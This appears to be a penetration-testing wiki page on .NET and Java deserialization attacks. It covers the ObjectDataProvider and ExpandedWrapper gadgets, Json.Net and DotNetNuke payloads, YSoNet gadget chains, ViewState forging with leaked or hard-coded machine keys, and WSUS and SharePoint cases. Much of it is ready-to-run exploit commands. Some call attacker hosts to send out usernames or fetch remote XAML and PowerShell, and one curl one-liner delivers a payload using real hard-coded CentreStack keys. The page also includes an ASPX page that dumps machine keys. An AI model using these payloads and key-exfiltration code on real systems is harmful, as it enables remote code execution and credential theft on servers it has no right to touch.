The **System.Windows.Data** namespace, found within the **PresentationFramework.dll** at `C:\Windows\Microsoft.NET\Framework\v4.0.30319\WPF`, is where the ObjectDataProvider is defined and implemented.

Using [**dnSpy**](https://github.com/0xd4d/dnSpy) you can **inspect the code** of the class we are interested in. In the image below we are seeing the code of **PresentationFramework.dll --> System.Windows.Data --> ObjectDataProvider --> Method name**

![ObjectDataProvider Gadget - How is this possible: Using dnSpy you can inspect the code of the class we are interested in. In the image below we are seeing the code of...](<../../images/image (427).png>)

When `MethodName` is set, `base.Refresh()` is called. The following image shows that path:

![ObjectDataProvider Gadget - How is this possible: As you can observe when MethodName is set base.Refresh() is called, lets take a look to what does it do](<../../images/image (319).png>)

Next, `this.BeginQuery()` runs. `ObjectDataProvider` overrides `BeginQuery` as shown below:

![ObjectDataProvider Gadget - How is this possible: Ok, lets continue seeing what does this.BeginQuery() does. BeginQuery is overridden by ObjectDataProvider and this is what it does](<../../images/image (345).png>)

At the end of the code, it calls `this.QueryWorker(null)`. The next image shows the relevant execution path:

![ObjectDataProvider Gadget - How is this possible: Note that at the end of the code it's calling this.QueryWorke(null). Let's see what does that execute](<../../images/image (596).png>)

This is not the complete `QueryWorker` function, but it shows the important part: **`this.InvokeMethodOnInstance(out ex);`**, where the configured method is invoked.

The following code demonstrates that setting _**MethodName**_ triggers execution:

Add _C:\Windows\Microsoft.NET\Framework\v4.0.30319\WPF\PresentationFramework.dll_ as a project reference to load `System.Windows.Data`.

---

## ExpandedWrapper — XmlSerializer + ExpandedWrapper in real targets

A very common vulnerable pattern is something like:

```csharp
Type t = Type.GetType(attackerControlledType);
XmlSerializer xs = new XmlSerializer(t);
object obj = xs.Deserialize(reader);
```

If the attacker controls both the **type name** and the **XML body**, `ExpandedWrapper<..., ObjectDataProvider>` can make `XmlSerializer` materialise an `ObjectDataProvider` in `ProjectedProperty0`. This is why **ExpandedWrapper** keeps showing up in real-world .NET deserialization bugs: the vulnerable code does **not** need to deserialize `Process` or `ObjectDataProvider` directly, it only needs to let the attacker pick a root type that `XmlSerializer` can instantiate.

A practical example is the historical **DotNetNuke `DNNPersonalization`** cookie bug, where attacker-controlled XML was deserialized after resolving the type with `Type.GetType(...)`. A minimal payload shape looks like:

```xml
<profile>
  <item key="name1:key1" type="System.Data.Services.Internal.ExpandedWrapper`2[[DotNetNuke.Common.Utilities.FileSystemUtils],[System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35]], System.Data.Services, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089">
    <ExpandedWrapperOfFileSystemUtilsObjectDataProvider xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
      <ExpandedElement/>
      <ProjectedProperty0>
        <MethodName>WriteFile</MethodName>
        <MethodParameters><anyType xsi:type="xsd:string">C:/windows/win.ini</anyType></MethodParameters>
        <ObjectInstance xsi:type="FileSystemUtils"/>
      </ProjectedProperty0>
    </ExpandedWrapperOfFileSystemUtilsObjectDataProvider>
  </item>
</profile>
```

This is the same primitive described in the first half of this page: `XmlSerializer` reconstructs the `ExpandedWrapper`, that wrapper reconstructs `ObjectDataProvider`, and setting `MethodName` / `MethodParameters` gives the attacker a controllable method invocation.

---

## Json.Net — Json.Net example

The following example shows how to **serialize and deserialize** an object with this library:

---

## Json.Net — Abusing Json.Net

Using [ysoserial.net](https://github.com/pwntester/ysoserial.net) I created the exploit:

```text
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
{
    '$type':'System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35',
    'MethodName':'Start',
    'MethodParameters':{
        '$type':'System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089',
        '$values':['cmd', '/c calc.exe']
    },
    'ObjectInstance':{'$type':'System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089'}
}
```

The following code can be used to **test the exploit**; successful execution launches Calculator:

---

## Json.Net — Json.NET exploitation prerequisites

Before assuming that `$type` is enough for RCE, quickly verify these conditions:

- The application must deserialize **attacker-controlled JSON** with `TypeNameHandling` different from `None` (`Auto`, `Objects`, or `All` are the usual dangerous values).
- If the target uses a restrictive `SerializationBinder` / `ISerializationBinder`, arbitrary gadget resolution may be blocked even when `TypeNameHandling` is enabled.
- `ObjectDataProvider` is a **WPF gadget** from `PresentationFramework.dll`, so it is much more common in **Windows / .NET Framework / desktop-enabled** targets than in minimal ASP.NET Core deployments.
- If the sink deserializes into a fixed DTO and never honours attacker-controlled type metadata, switch to another gadget or another formatter instead of forcing `ObjectDataProvider`.

---

## Advanced .NET Gadget Chains (YSoNet & ysoserial.net)

The ObjectDataProvider + ExpandedWrapper technique introduced above is only one of MANY gadget chains that can be abused when an application performs **unsafe .NET deserialization**.  Modern red-team tooling such as **[YSoNet](https://github.com/irsdl/ysonet)** (and the older [ysoserial.net](https://github.com/pwntester/ysoserial.net)) automate the creation of **ready-to-use malicious object graphs** for dozens of gadgets and serialization formats.

Below is a condensed reference of the most useful chains shipped with *YSoNet* together with a quick explanation of how they work and example commands to generate the payloads.

| Gadget Chain | Key Idea / Primitive | Common Serializers | YSoNet one-liner |
|--------------|----------------------|--------------------|------------------|
| **TypeConfuseDelegate** | Corrupts the `DelegateSerializationHolder` record so that, once materialised, the delegate points to *any* attacker supplied method (e.g. `Process.Start`) | `BinaryFormatter`, `SoapFormatter`, `NetDataContractSerializer` | `ysonet.exe TypeConfuseDelegate "calc.exe" > payload.bin` |
| **ActivitySurrogateSelector** | Abuses `System.Workflow.ComponentModel.ActivitySurrogateSelector` to *bypass .NET ≥4.8 type-filtering* and directly invoke the **constructor** of a provided class or **compile** a C# file on the fly | `BinaryFormatter`, `NetDataContractSerializer`, `LosFormatter` | `ysonet.exe ActivitySurrogateSelectorFromFile ExploitClass.cs;System.Windows.Forms.dll > payload.dat` |
| **DataSetOldBehaviour** | Leverages the **legacy XML** representation of `System.Data.DataSet` to instantiate arbitrary types by filling the `<ColumnMapping>` / `<DataType>` fields (optionally faking the assembly with `--spoofedAssembly`) | `LosFormatter`, `BinaryFormatter`, `XmlSerializer` | `ysonet.exe DataSetOldBehaviour "<DataSet>…</DataSet>" --spoofedAssembly mscorlib > payload.xml` |
| **GetterCompilerResults** | On WPF-enabled runtimes (> .NET 5) chains property getters until reaching `System.CodeDom.Compiler.CompilerResults`, then *loads* a DLL supplied with `-c` | `Json.NET` typeless, `MessagePack` typeless | `ysonet.exe GetterCompilerResults -c "C:\Temp\loader.dll" > payload.json` |
| **BaseActivationFactory** | Newer Json.NET chain for **.NET 5/6/7 with WPF enabled** that reaches `WinRT.BaseActivationFactory` and causes local/UNC native DLL loading | `Json.NET` | `ysonet.exe -g BaseActivationFactory -f Json.NET -c "C:\Temp\poc.dll" > payload.json` |
| **ObjectDataProvider** (review) | Uses WPF `System.Windows.Data.ObjectDataProvider` to call an arbitrary static method with controlled arguments.  YSoNet adds a convenient `--xamlurl` variant to host the malicious XAML remotely | `BinaryFormatter`, `Json.NET`, `XAML`, *etc.* | `ysonet.exe ObjectDataProvider --xamlurl http://attacker/o.xaml > payload.xaml` |
| **PSObject (CVE-2017-8565)** | Embeds `ScriptBlock` into `System.Management.Automation.PSObject` that executes when PowerShell deserialises the object | PowerShell remoting, `BinaryFormatter` | `ysonet.exe PSObject "Invoke-WebRequest http://attacker/evil.ps1" > psobj.bin` |

> [!TIP]
> All payloads are **written to *stdout*** by default, making it trivial to pipe them into other tooling (e.g. ViewState generators, base64 encoders, HTTP clients).

For this specific page, the important takeaway is that **YSoNet's `ObjectDataProvider` generator is not limited to Json.NET**. It currently supports several other interesting sinks, including **`XmlSerializer (2)`**, **`JavaScriptSerializer`**, **`Xaml (4)`**, and **`DataContractSerializer (2)`**, so the same gadget is reusable even when `$type` injection is not happening through JSON.

---

## Advanced .NET Gadget Chains (YSoNet & ysoserial.net) — Building / Installing YSoNet

If no pre-compiled binaries are available under *Actions ➜ Artifacts* / *Releases*, the following **PowerShell** one-liner will set up a build environment, clone the repository and compile everything in *Release* mode:

```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force;
[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072;
iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'));
choco install visualstudio2022community visualstudio2022-workload-nativedesktop msbuild.communitytasks nuget.commandline git --yes;

git clone https://github.com/irsdl/ysonet
cd ysonet
nuget restore ysonet.sln
msbuild ysonet.sln -p:Configuration=Release
```

The compiled `ysonet.exe` can then be found under `ysonet/bin/Release/`.

---

## Real‑world sink: Sitecore convertToRuntimeHtml → BinaryFormatter

A practical .NET sink reachable in authenticated Sitecore XP Content Editor flows:

- Sink API: `Sitecore.Convert.Base64ToObject(string)` wraps `new BinaryFormatter().Deserialize(...)`.
- Trigger path: pipeline `convertToRuntimeHtml` → `ConvertWebControls`, which searches for a sibling element with `id="{iframeId}_inner"` and reads a `value` attribute that is treated as base64‐encoded serialized data. The result is cast to string and inserted into the HTML.

- Gadget: any BinaryFormatter chain returning a string (side‑effects run during deserialization). See YSoNet/ysoserial.net to generate payloads.

For a full chain that starts pre‑auth with HTML cache poisoning in Sitecore and leads to this sink:

---

## Case study: WSUS unsafe .NET deserialization (CVE-2025-59287)

- Product/role: Windows Server Update Services (WSUS) role on Windows Server 2012 → 2025.
- Attack surface: IIS-hosted WSUS endpoints over HTTP/HTTPS on TCP 8530/8531 (often exposed internally; Internet exposure is high risk).
- Root cause: Unauthenticated deserialization of attacker-controlled data using legacy formatters:
  - `GetCookie()` endpoint deserializes an `AuthorizationCookie` with `BinaryFormatter`.
  - `ReportingWebService` performs unsafe deserialization via `SoapFormatter`.
- Impact: A crafted serialized object triggers a gadget chain during deserialization, leading to arbitrary code execution as `NT AUTHORITY\SYSTEM` under either the WSUS service (`wsusservice.exe`) or the IIS app pool `wsuspool` (`w3wp.exe`).

Practical exploitation notes
- Discovery: Scan for WSUS on TCP 8530/8531. Treat any pre-auth serialized blob reaching WSUS web methods as a potential sink for `BinaryFormatter`/`SoapFormatter` payloads.
- Payloads: Use YSoNet/ysoserial.net to generate `BinaryFormatter` or `SoapFormatter` chains (e.g., `TypeConfuseDelegate`, `ActivitySurrogateSelector`, `ObjectDataProvider`).
- Expected process lineage on success:
  - `wsusservice.exe -> cmd.exe -> cmd.exe -> powershell.exe`
  - `w3wp.exe (wsuspool) -> cmd.exe -> cmd.exe -> powershell.exe`

---

## Serializable — Conclusion (classic scenario)

As you can see in this very basic example, the “vulnerability” here appears because the **readObject()** method is **calling other attacker-controlled code**. In real-world gadget chains, thousands of classes contained in external libraries (Commons-Collections, Spring, Groovy, Rome, SnakeYAML, etc.) can be abused – the attacker only needs *one* reachable gadget to get code execution.

---

---

## 2023-2025: What changed in real-world Java deserialization bugs?

Recent cases are a good reminder that `ObjectInputStream` bugs are no longer just “upload a `.ser` file to a legacy HTTP endpoint”:

* **Broker / queue consumers**: Spring-Kafka (`CVE-2023-34040`) showed that deserializing exception headers from attacker-controlled topics is enough if the consumer enables the unusual `checkDeserExWhen*` flags.
* **Client-side trust of remote servers**: the Aerospike Java client (`CVE-2023-36480`) deserialized objects received from the server. The vendor response was notable: newer clients removed Java runtime serialization/deserialization support instead of trying to preserve it behind a weak filter.
* **“Restricted” streams are often still too broad**: `pac4j-core` (`CVE-2023-25581`) tried to protect deserialization with `RestrictedObjectInputStream`, but the accepted class set was still large enough to make gadget abuse possible.

The offensive lesson is that the dangerous trust boundary is often **not** “user uploads a blob”, but “some component the developer considered trusted can inject bytes into a stream that eventually reaches `readObject()`”.

If you need low-noise reachability checks before spending time on full gadget research, use the dedicated Java pages for:

---

## Forging the payload with ysoserial.net — Modern targets (.NET 4.5 and above)

Modern ViewState derivation uses the target **page path** and **application path** when deriving the protection material, so you normally need both:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "cmd /c whoami" \
  --path="/content/default.aspx" \
  --apppath="/" \
  --validationalg="HMACSHA256" \
  --validationkey="<VALIDATION_KEY>" \
  --decryptionalg="AES" \
  --decryptionkey="<DECRYPTION_KEY>"
```

If the payload fails and you suspect the **path** or **app path** is wrong, retry with `--isdebug`. The plugin prints the derived values and helps validate whether your guess matches the target's `__VIEWSTATEGENERATOR` / path logic.

Recent `ysoserial.net` builds also expose `--minify`, which is handy when you need to keep the forged payload short enough for WAF, proxy, or URL-length constraints.

---

## Common gotchas — `__VIEWSTATEGENERATOR` is helpful, but mostly for legacy targets

`ysoserial.net`'s ViewState plugin explicitly treats `--generator` as a **legacy** shortcut. For **.NET 4.5+** you should expect to need the real `--path` and `--apppath` values.

---

## Common gotchas — `ViewStateUserKey` will break otherwise valid payloads

If the application binds ViewState to a user, session, or anti-CSRF token, you must include the same value when generating the payload:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "cmd /c whoami" \
  --path="/content/default.aspx" \
  --apppath="/" \
  --validationalg="HMACSHA256" \
  --validationkey="<VALIDATION_KEY>" \
  --decryptionalg="AES" \
  --decryptionkey="<DECRYPTION_KEY>" \
  --viewstateuserkey="<KNOWN_OR_GUESSED_VSUK>"
```

#### Recovering `ViewStateUserKey` in practice

Once the keys are known, `ViewStateUserKey` is the most common reason for a forged payload to fail. In real applications, it is often derived from:

- `Session.SessionID`
- `__AntiXsrfToken` / anti-CSRF cookies
- A value stored in `web.config`, `appSettings`, `Global.asax`, or a shared `BasePage`

If you already have filesystem access or an ASPX execution primitive, grep for it directly:

```bash
rg -n "ViewStateUserKey|AntiXsrf|__AntiXsrfToken|Session\.SessionID" .
```

If you only have HTTP access, inspect the response cookies before guessing blindly. Current `badsecrets` / `crapsecrets` logic already tries common candidates such as `ASP.NET_SessionId`, `__AntiXsrfToken`, and small built-in wordlists, so they are also useful for validating whether the missing piece is really the per-user salt.

---

## Common gotchas — GET requests can also work

Although POST is the common delivery path, some applications also parse `__VIEWSTATE` from a **GET** request. This is useful when trying to stay close to the application's normal traffic or when replaying a payload through a URL-based gadget delivery point.

---

## Common gotchas — Start with the highest-value endpoints

Once you know the keys, test the pages that are both **reachable pre-auth** and **guaranteed to post back** before spending time on random forms. Recent real-world examples include:

- SharePoint `/_layouts/15/ToolPane.aspx` (see the [SharePoint page](../../network-services-pentesting/pentesting-web/microsoft-sharepoint.md))
- Sitecore `/sitecore/blocked.aspx`, which was abused in 2025 when older deployments reused a published sample `machineKey`

In practice, license, error, login, and admin helper pages are often better initial sinks than the main application workflow because they expose a stable hidden `__VIEWSTATE` field without requiring a full authenticated UI path.

---

## Common gotchas — `__EVENTVALIDATION` can be abused with the same secrets

The same signing material can also become useful against `__EVENTVALIDATION`, but exploitation is more constrained than normal ViewState abuse: you need a **POST** request, a page that actually processes input, and a **valid control/input name**.

On **.NET 4.5+**, the secret is reused with a **different cryptographic purpose string**: `__VIEWSTATE` uses `WebForms.HiddenFieldPageStatePersister.ClientState`, while `__EVENTVALIDATION` uses `WebForms.ClientScriptManager.EventValidation`. So if a forged ViewState works but a forged event payload does not, double-check the **page/app path**, the **specific purpose**, and whether the target control is actually allowed to raise that event.

---

## Why this still matters in 2025-2026

This workflow is still very relevant because attackers increasingly do **not** need an additional bug once the keys are known:

- Microsoft reported in **February 2025** that threat actors were abusing **publicly disclosed ASP.NET machine keys** to generate valid malicious ViewState blobs.
- Mandiant documented in **September 2025** that Sitecore deployments reusing an old **sample `machineKey`** could be hit pre-auth through `/sitecore/blocked.aspx`, turning a documentation mistake into direct ViewState RCE.
- SANS observed in **August 2025** that post-exploitation SharePoint activity frequently included **dumping machine keys first**, because one recovered key pair can be replayed laterally against sibling IIS applications.
- In shared IIS / SharePoint farms, one recovered key pair can often be **replayed laterally** against sibling applications that trust the same configuration.

So, once you recover a single valid key pair, immediately test:

- Other virtual directories on the same host
- Sibling nodes behind the load balancer
- Admin-only pages that expose richer gadget surfaces
- Alternate state parameters such as `__EVENTVALIDATION`

---

## What is ViewState

**ViewState** serves as the default mechanism in ASP.NET to maintain page and control data across web pages. During the rendering of a page's HTML, the current state of the page and values to be preserved during a postback are serialized into base64-encoded strings. These strings are then placed in hidden ViewState fields.

ViewState information can be characterized by the following properties or their combinations:

- **Base64**:
  - This format is utilized when both `EnableViewStateMac` and `ViewStateEncryptionMode` attributes are set to false.
- **Base64 + MAC (Message Authentication Code) Enabled**:
  - Activation of MAC is achieved by setting the `EnableViewStateMac` attribute to true. This provides integrity verification for ViewState data.
- **Base64 + Encrypted**:
  - Encryption is applied when the `ViewStateEncryptionMode` attribute is set to true, ensuring the confidentiality of ViewState data.

---

## Test Cases — Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false

In order to **enable ViewState MAC** for a **specific page** we need to make following changes on a specific aspx file:

```bash
<%@ Page Language="C#" AutoEventWireup="true" CodeFile="hello.aspx.cs" Inherits="hello" enableViewStateMac="True"%>
```

We can also do it for **overall** application by setting it on the **web.config** file as shown below:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
<system.web>
<customErrors mode="Off" />
 <machineKey validation="SHA1" validationKey="C551753B0325187D1759B4FB055B44F7C5077B016C02AF674E8DE69351B69FEFD045A267308AA2DAB81B69919402D7886A6E986473EEEC9556A9003357F5ED45" />
 <pages enableViewStateMac="true" />
</system.web>
</configuration>
```

As the parameter is MAC protected this time to successfully execute the attack we first need the key used.

You can try [**Blacklist3r (`AspDotNetWrapper.exe`)**](https://github.com/NotSoSecure/Blacklist3r/tree/master/MachineKey/AspDotNetWrapper) to find the key in use.

```
AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata /wEPDwUKLTkyMTY0MDUxMg9kFgICAw8WAh4HZW5jdHlwZQUTbXVsdGlwYXJ0L2Zvcm0tZGF0YWRkbdrqZ4p5EfFa9GPqKfSQRGANwLs= --decrypt --purpose=viewstate --modifier=6811C9FF --macdecode --TargetPagePath "/Savings-and-Investments/Application/ContactDetails.aspx" -f out.txt --IISDirPath="/"

--encrypteddata : __VIEWSTATE parameter value of the target application
--modifier : __VIEWSTATEGENERATOR parameter value
```

[**Badsecrets**](https://github.com/blacklanternsecurity/badsecrets) is another tool which can identify known `machineKey` values. It is written in Python, so unlike Blacklist3r, there is no Windows dependency. The old standalone `blacklist3r.py` helper was removed, so the **current** workflow is to use the main `badsecrets` CLI in URL mode:

```bash
pip install badsecrets
badsecrets --url https://target/page.aspx
```

This mode carves the response for cryptographic artifacts and tests any discovered `__VIEWSTATE` / `__VIEWSTATEGENERATOR` values against the built-in `machineKey` corpus.

If the page uses **split ViewState**, reassemble all parts before manual testing:

```html
<input type="hidden" name="__VIEWSTATEFIELDCOUNT" value="3" />
<input type="hidden" name="__VIEWSTATE" value="<part0>" />
<input type="hidden" name="__VIEWSTATE1" value="<part1>" />
<input type="hidden" name="__VIEWSTATE2" value="<part2>" />
```

Concatenate `__VIEWSTATE`, `__VIEWSTATE1`, `__VIEWSTATE2`, and so on in order. Modern `badsecrets` already handles `__VIEWSTATEFIELDCOUNT` reassembly automatically.

If the application **doesn't render `__VIEWSTATE` at all**, don't stop there: modern `badsecrets` can also test `WebResource.axd` and `ScriptResource.axd` tokens (`ASPNET_Resource`) against known `machineKey` values, which is useful when the page only exposes ASP.NET resource URLs.

To search for vulnerable targets at scale, in conjunction with subdomain enumeration, the `badsecrets` [**BBOT**](https://github.com/blacklanternsecurity/bbot) module can be used:

```bash
bbot -f subdomain-enum -m badsecrets -t evil.corp
```

![https://user-images.githubusercontent.com/24899338/227028780-950d067a-4a01-481f-8e11-41fabed1943a.png](https://user-images.githubusercontent.com/24899338/227028780-950d067a-4a01-481f-8e11-41fabed1943a.png)

If you are lucky and the key is found, you can proceed with the attack using [**YSoSerial.Net**](https://github.com/pwntester/ysoserial.net)**:**

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName" --generator=CA0B0334 --validationalg="SHA1" --validationkey="C551753B0325187D1759B4FB055B44F7C5077B016C02AF674E8DE69351B69FEFD045A267308AA2DAB81B69919402D7886A6E986473EEEC9556A9003357F5ED45"

--generator = {__VIEWSTATEGENERATOR parameter value}
```

Recent `ysoserial.net` documentation explicitly notes that `--generator` is mainly useful for **.NET <= 4.0** / legacy mode. When `__VIEWSTATEGENERATOR` is **not** exposed, or the target runs **.NET 4.5+**, use the real page and app paths instead:

```bash
--apppath="/" --path="/hello.aspx"
```

---

## Test Cases — Test Case: 4 – .Net >= 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true/false except both attribute to false

We can force the usage of ASP.NET framework by specifying the below parameter inside the web.config file as shown below.

```xml
<httpRuntime targetFramework="4.5" />
```

Alternatively, this can be done by specifying the below option inside the `machineKey` parameter of the `web.config` file.

```bash
compatibilityMode="Framework45"
```

As in the previous case, the **value is encrypted**. To send a **valid payload**, the attacker **needs the key**.

You can try [**Blacklist3r (`AspDotNetWrapper.exe`)**](https://github.com/NotSoSecure/Blacklist3r/tree/master/MachineKey/AspDotNetWrapper) to find the key in use:

```
AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata bcZW2sn9CbYxU47LwhBs1fyLvTQu6BktfcwTicOfagaKXho90yGLlA0HrdGOH6x/SUsjRGY0CCpvgM2uR3ba1s6humGhHFyr/gz+EP0fbrlBEAFOrq5S8vMknE/ZQ/8NNyWLwg== --decrypt --purpose=viewstate  --valalgo=sha1 --decalgo=aes --IISDirPath "/" --TargetPagePath "/Content/default.aspx"

--encrypteddata = {__VIEWSTATE parameter value}
--IISDirPath = {Directory path of website in IIS}
--TargetPagePath = {Target page path in application}
```

For a more detailed description for IISDirPath and TargetPagePath [refer here](https://soroush.secproject.com/blog/2019/04/exploiting-deserialisation-in-asp-net-via-viewstate/)

Or, with [**Badsecrets**](https://github.com/blacklanternsecurity/badsecrets), let URL mode carve the page and test the captured ViewState / generator automatically:

```bash
pip install badsecrets
badsecrets --url https://target/content/default.aspx
```

![https://user-images.githubusercontent.com/24899338/227043316-13f0488f-5326-46cc-9604-404b908ebd7b.png](https://user-images.githubusercontent.com/24899338/227043316-13f0488f-5326-46cc-9604-404b908ebd7b.png)

Once a valid Machine key is identified, **the next step is to generate a serialized payload using** [**YSoSerial.Net**](https://github.com/pwntester/ysoserial.net)

```
ysoserial.exe -p ViewState  -g TextFormattingRunProperties -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName" --path="/content/default.aspx" --apppath="/" --decryptionalg="AES" --decryptionkey="F6722806843145965513817CEBDECBB1F94808E4A6C0B2F2"  --validationalg="SHA1" --validationkey="C551753B0325187D1759B4FB055B44F7C5077B016C02AF674E8DE69351B69FEFD045A267308AA2DAB81B69919402D7886A6E986473EEEC9556A9003357F5ED45"
```

If you have the value of `__VIEWSTATEGENERATOR` you can try to **use** the `--generator` parameter with that value and **omit** the parameters `--path` and `--apppath`

![Test Case: 3 – .Net < 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true - Test Case: 4 – .Net = 4.5 and EnableViewStateMac=true/false and...](https://notsosecure.com/sites/all/assets/group/nss_uploads/2019/06/4.2.png)

A successful exploitation of the ViewState deserialization vulnerability will lead to an out-of-band request to an attacker-controlled server, which includes the username. This kind of exploit is demonstrated in a proof of concept (PoC) which can be found through a resource titled "Exploiting ViewState Deserialization using Blacklist3r and YsoSerial.NET". For further details on how the exploitation process works and how to utilize tools like Blacklist3r for identifying the MachineKey, you can review the provided [PoC of Successful Exploitation](https://www.notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net/#PoC).

---

## Test Cases — Test Case 6 – ViewStateUserKeys is being used

The **ViewStateUserKey** property can be used to **defend** against a **CSRF attack**. If such a key has been defined in the application and we try to generate the **ViewState** payload with the methods discussed till now, the **payload won’t be processed by the application**.\
You need to use one more parameter in order to create correctly the payload:

```bash
--viewstateuserkey="randomstringdefinedintheserver"
```

---

## Test Cases — Result of a Successful Exploitation <a href="#poc" id="poc"></a>

For all the test cases, if the ViewState YSoSerial.Net payload works **successfully** then the server often responds with a `500 Internal Server Error` containing text such as `The state information is invalid for this page and might be corrupted`, while the **out-of-band request still fires**.

For more background on this behavior, review the [NotSoSecure writeup](https://www.notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net/).

---

## Test Cases — Dumping ASP.NET Machine Keys via Reflection (SharPyShell/SharePoint ToolShell)

Attackers who are able to **upload or execute arbitrary ASPX code** inside the target web root can directly retrieve the secret keys that protect `__VIEWSTATE` instead of bruteforcing them.  
A minimal payload that leaks the keys leverages internal .NET classes through reflection:

```csharp
<%@ Import Namespace="System.Web.Configuration" %>
<%@ Import Namespace="System.Reflection" %>
<script runat="server">
public void Page_Load(object sender, EventArgs e)
{
    var asm = Assembly.Load("System.Web");
    var sect = asm.GetType("System.Web.Configuration.MachineKeySection");
    var m = sect.GetMethod("GetApplicationConfig", BindingFlags.Static | BindingFlags.NonPublic);
    var cfg = (MachineKeySection)m.Invoke(null, null);
    // Output: ValidationKey|DecryptionKey|Algorithm|CompatibilityMode
    Response.Write($"{cfg.ValidationKey}|{cfg.DecryptionKey}|{cfg.Decryption}|{cfg.CompatibilityMode}");
}
</script>
```

Requesting the page prints the **ValidationKey**, **DecryptionKey**, the encryption algorithm and the ASP.NET compatibility mode. These values can now be fed straight into **ysoserial.net** to create a valid, signed `__VIEWSTATE` gadget. For **modern** targets prefer the real path-based derivation:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "powershell -nop -c \"whoami\"" \
  --path="/_layouts/15/ToolPane.aspx" --apppath="/" \
  --validationkey=<VALIDATION_KEY> --validationalg=<VALIDATION_ALG> \
  --decryptionkey=<DECRYPTION_KEY> --decryptionalg=<DECRYPTION_ALG> \
  --minify
curl -d "__VIEWSTATE=<PAYLOAD>" https://victim/_layouts/15/ToolPane.aspx
```

Use `--generator` and `--islegacy` only when you know the page is using the **legacy** signing logic (**.NET <= 4.0**). If you need the exact flag combinations after obtaining the keys, check the [sister page about exploiting ViewState when the secret is known](exploiting-__viewstate-knowing-the-secret.md).

This **key-exfiltration primitive** was mass-exploited against on-prem SharePoint servers in 2025 ("ToolShell" – CVE-2025-53770/53771); see the related [SharePoint page](../../network-services-pentesting/pentesting-web/microsoft-sharepoint.md). The same technique is applicable to any ASP.NET application where an attacker can run server-side code.

---

## 2024-2025 Real-world Exploitation Scenarios and Hard-coded Machine Keys — Microsoft “publicly disclosed machine keys” wave (Dec 2024 – Feb 2025)

Microsoft described mass exploitation of ASP.NET sites where the *machineKey* had previously been leaked on public sources (GitHub gists, blog posts, paste sites). Adversaries enumerated these keys and generated valid `__VIEWSTATE` gadgets with recent `ysoserial.net` options such as `--minify` and `--islegacy`: 

```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "whoami" \
  --validationkey=<LEAKED_VALIDATION_KEY> --validationalg=SHA1 \
  --decryptionkey=<LEAKED_DECRYPTION_KEY> --decryptionalg=AES \
  --generator=<VIEWSTATEGEN> --minify
```

Targets that keep reusing the same static keys across farms stay vulnerable indefinitely, so prioritize legacy deployments that still expose hard-coded material.

---

## 2024-2025 Real-world Exploitation Scenarios and Hard-coded Machine Keys — CVE-2025-30406 – Gladinet CentreStack / Triofox hard-coded keys

Kudelski Security and later defenders observed a very practical pattern: products shipping with **static / hard-coded `machineKey` values** turn ViewState deserialization into an **internet-scale** issue. In the CentreStack / Triofox case, unauthenticated attackers could forge `__VIEWSTATE` for the login page because every installation trusted the same keys.

One-liner exploit:

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "calc.exe" \
  --validationkey=ACC97055B2A494507D7D7C92DC1C854E8EA7BF4C \
  --validationalg=SHA1 \
  --decryptionkey=1FB1DEBB8B3B492390B2ABC63E6D1B53DC9CA2D7 \
  --decryptionalg=AES --generator=24D41AAB --minify \
  | curl -d "__VIEWSTATE=$(cat -)" http://victim/portal/loginpage.aspx
```

This is a good reminder that **recovering one valid key pair is often enough to pivot across every sibling node or customer tenant that reuses it**.

---

## DNS request on deserialization

The `java.net.URL` class implements `Serializable`, so instances can be included in a Java serialization stream.

```java
public final class URL implements java.io.Serializable {
```

`URL` has a useful side effect for detection: host comparison may require name resolution, and both `equals()` and `hashCode()` are documented as potentially blocking operations. A lookup is not guaranteed on every invocation because the URL object and the resolver can cache results, but a deliberately prepared object can make deserialization perform a DNS lookup.

One way to reach `URL.hashCode()` is to use the URL as a `HashMap` key. While reconstructing a serialized map, `HashMap.readObject()` hashes each key:

```java
private void readObject(java.io.ObjectInputStream s)
        throws IOException, ClassNotFoundException {
        [   ...   ]
    for (int i = 0; i < mappings; i++) {
        [   ...   ]
        putVal(hash(key), key, value, false, false);
    }
```

The relevant call is `hash(key)`, whose implementation invokes the key's `hashCode()` method:

```java
static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

Consequently, deserializing a `HashMap` containing a URL key can execute `URL.hashCode()`.

The relevant part of `URL.hashCode()` is:

```java
 public synchronized int hashCode() {
        if (hashCode != -1)
            return hashCode;

        hashCode = handler.hashCode(this);
        return hashCode;
```

When the cached value is `-1`, the method delegates to the URL stream handler. The handler's calculation includes the host address:

```java
 protected int hashCode(URL u) {
        int h = 0;

        // Generate the protocol part.
        String protocol = u.getProtocol();
        if (protocol != null)
            h += protocol.hashCode();

        // Generate the host part.
        InetAddress addr = getHostAddress(u);
        [   ...   ]
```

